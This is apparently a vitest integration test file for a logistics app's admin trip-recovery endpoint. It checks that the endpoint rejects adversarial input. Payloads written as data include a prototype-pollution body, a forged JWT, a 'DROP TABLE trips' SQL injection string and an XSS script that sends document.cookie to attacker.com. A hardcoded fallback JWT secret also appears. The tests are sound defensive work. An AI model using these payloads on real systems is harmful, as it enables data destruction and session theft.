/**
 * ==============================================================================
 * Admin Recovery Adversarial Penetration Tests — Rescue Trip Desk (ADM-029 / US-065)
 * File: tests/integration/admin-recovery.recover.adversarial.test.ts
 *
 * Attacks the rescue trip spawning desk with prototype tampering, SQLi/XSS,
 * RBAC privilege escalations, and strict schema bypasses.
 * Adheres strictly to GEMINI.md Commandment 5 (OWASP ASVS v4.0 Compliance).
 * ==============================================================================
 */

import { describe, it, expect, beforeEach } from 'vitest';
import request from 'supertest';
import jwt from 'jsonwebtoken';
import { createApp } from '../../src/app.js';
import { InMemoryAdminRecoveryRepository } from '../helpers/in-memory-admin-recovery.repository.js';
import { createAdminRecoveryModule } from '../../src/modules/admin-recovery/index.js';
import {
  AdminTripRecoveryEntity,
  RescueDriverSummaryDto,
} from '../../src/modules/admin-recovery/types/admin-recovery.types.js';
import { env } from '../../src/config/env.config.js';

describe('Admin Recovery — Adversarial Penetration Tests (ADM-029)', () => {
  let repository: InMemoryAdminRecoveryRepository;
  let app: any;

  const jwtSecret =
    env.JWT_ACCESS_SECRET ||
    process.env.JWT_SECRET ||
    'hired-default-dev-jwt-secret-2026';

  const validParentTripId = 'e0000000-0000-0000-0000-000000000001';
  const originalDriverId = 'd0000000-0000-0000-0000-000000000001';
  const validRescueDriverId = 'd0000000-0000-0000-0000-000000000002';

  const generateToken = (payload: { id: string; role?: string; isSuperAdmin?: boolean }) => {
    return jwt.sign(
      {
        sub: payload.id,
        id: payload.id,
        role: payload.role || 'SUPER_ADMIN',
        isSuperAdmin: payload.isSuperAdmin ?? false,
      },
      jwtSecret,
      { expiresIn: '1h' }
    );
  };

  const adminToken = generateToken({
    id: 'a1111111-1111-1111-1111-111111111111',
    role: 'SUPER_ADMIN',
  });

  const mockInterruptedTrip: AdminTripRecoveryEntity = {
    id: validParentTripId,
    code: 'TRP-20261023-1001',
    orderId: 'b0000000-0000-0000-0000-000000000001',
    driverId: originalDriverId,
    status: 'INTERRUPTED',
    scheduledAt: new Date('2026-10-23T08:00:00Z'),
    startedAt: new Date('2026-10-23T08:30:00Z'),
    endedAt: null,
    pickupLatitude: 12.9716,
    pickupLongitude: 77.5946,
    destinationLatitude: 13.0827,
    destinationLongitude: 80.2707,
    pickupAddress: 'Warehouse A, Bangalore',
    dropAddress: 'Distribution Hub B, Chennai',
    strandedLatitude: 12.8392,
    strandedLongitude: 77.6711,
    requiresRescueDriver: true,
    interruptionReason: 'Engine cracked',
    interruptedAt: new Date('2026-10-23T09:15:00Z'),
    dispositionCode: null,
    cargoStatus: null,
    parentTripId: null,
    notes: '[2026-10-23T09:15:00Z] Trip marked INTERRUPTED.',
    dropOtp: null,
    closureNote: null,
    createdAt: new Date('2026-10-23T07:45:00Z'),
    updatedAt: new Date('2026-10-23T09:15:00Z'),
  };

  const validRescueDriver: RescueDriverSummaryDto = {
    id: validRescueDriverId,
    driverCode: 'DRV-1002',
    fullName: 'Rescue Specialist',
    phone: '+919876543210',
    status: 'ACTIVE',
    vehicleNumber: 'KA-01-AB-9999',
  };

  beforeEach(() => {
    repository = new InMemoryAdminRecoveryRepository();
    repository.seedTrip(mockInterruptedTrip);
    repository.seedDriver(validRescueDriver);

    const module = createAdminRecoveryModule(repository);
    app = createApp({ customAdminRecoveryModule: module });
  });

  describe('Suite 1: Prototype Tampering & Mass Assignment Attack Vectors', () => {
    it('should defend against prototype pollution payloads and reject them via strict schema', async () => {
      const rawPayload = `{"rescueDriverId": "${validRescueDriverId}", "__proto__": {"polluted": true}}`;

      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${adminToken}`)
        .set('Content-Type', 'application/json')
        .send(rawPayload);

      expect(response.status).toBe(400);
      expect(response.body.success).toBe(false);
      expect((Object.prototype as any).polluted).toBeUndefined();
    });

    it('should reject mass assignment attempts injecting unexpected fields', async () => {
      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${adminToken}`)
        .send({
          rescueDriverId: validRescueDriverId,
          role: 'SUPER_ADMIN',
          isSuperAdmin: true,
          status: 'COMPLETED',
        });

      expect(response.status).toBe(400);
      expect(response.body.success).toBe(false);
      expect(response.body.error.code).toBe('VALIDATION_ERROR');
    });
  });

  describe('Suite 2: Authentication & RBAC Penetration Vectors', () => {
    it('should reject malformed Bearer tokens with 401', async () => {
      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', 'Bearer not.a.valid.jwt.token')
        .send({ rescueDriverId: validRescueDriverId });

      expect(response.status).toBe(401);
      expect(response.body.success).toBe(false);
    });

    it('should reject forged JWT signed with an untrusted secret', async () => {
      const forgedToken = jwt.sign(
        { sub: 'hacker-id', role: 'SUPER_ADMIN', isSuperAdmin: true },
        'untrusted-hacker-secret-key-12345',
        { expiresIn: '1h' }
      );

      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${forgedToken}`)
        .send({ rescueDriverId: validRescueDriverId });

      expect(response.status).toBe(401);
      expect(response.body.success).toBe(false);
    });

    it('should reject expired JWT tokens with 401', async () => {
      const expiredToken = jwt.sign(
        { sub: 'admin-id', role: 'SUPER_ADMIN' },
        jwtSecret,
        { expiresIn: '-1s' }
      );

      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${expiredToken}`)
        .send({ rescueDriverId: validRescueDriverId });

      expect(response.status).toBe(401);
      expect(response.body.success).toBe(false);
    });
  });

  describe('Suite 3: SQL Injection & XSS Attack Neutralization', () => {
    it('should soft-reject recover with SQLi notes without SQL execution or crash', async () => {
      const sqlPayload = "'; DROP TABLE trips; SELECT * FROM users WHERE '1'='1";

      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${adminToken}`)
        .send({
          rescueDriverId: validRescueDriverId,
          notes: sqlPayload,
        });

      expect(response.status).toBe(400);
      expect(response.body.success).toBe(false);
      expect(response.body.error.message).toContain(
        'Rescue recovery trip spawning is unavailable: parent/rescue trip linkage has been removed'
      );

      // Soft-disabled path must not mutate parent trip notes
      const parent = await repository.findTripById(validParentTripId);
      expect(parent).not.toBeNull();
      expect(parent?.notes).not.toContain(sqlPayload);
    });

    it('should soft-reject recover with XSS notes without executing or mutating state', async () => {
      const xssPayload = '<script>window.location="http://attacker.com/steal?cookie="+document.cookie</script>';

      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${adminToken}`)
        .send({
          rescueDriverId: validRescueDriverId,
          notes: xssPayload,
        });

      expect(response.status).toBe(400);
      expect(response.body.success).toBe(false);
      expect(response.body.error.message).toContain(
        'Rescue recovery trip spawning is unavailable: parent/rescue trip linkage has been removed'
      );

      const parent = await repository.findTripById(validParentTripId);
      expect(parent?.notes).not.toContain(xssPayload);
    });
  });

  describe('Suite 4: Zero Credential & Secret Leakage Defense', () => {
    it('should ensure soft-reject response JSON contains zero passwords, hashes, tokens or OTPs', async () => {
      const response = await request(app)
        .post(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${adminToken}`)
        .send({ rescueDriverId: validRescueDriverId });

      expect(response.status).toBe(400);
      expect(response.body.error.message).toContain(
        'Rescue recovery trip spawning is unavailable: parent/rescue trip linkage has been removed'
      );

      const rawJson = JSON.stringify(response.body);
      expect(rawJson).not.toContain('password');
      expect(rawJson).not.toContain('passwordHash');
      expect(rawJson).not.toContain('token');
      expect(rawJson).not.toContain('secret');
      expect(rawJson).not.toContain('refreshToken');
    });
  });

  describe('Suite 5: Disallowed HTTP Methods & State Immutability', () => {
    it('should reject GET requests on /api/v1/staff/trips/:id/recover', async () => {
      const response = await request(app)
        .get(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${adminToken}`);

      expect([404, 405]).toContain(response.status);
    });

    it('should reject DELETE requests on /api/v1/staff/trips/:id/recover', async () => {
      const response = await request(app)
        .delete(`/api/v1/staff/trips/${validParentTripId}/recover`)
        .set('Authorization', `Bearer ${adminToken}`);

      expect([404, 405]).toContain(response.status);
    });
  });
});
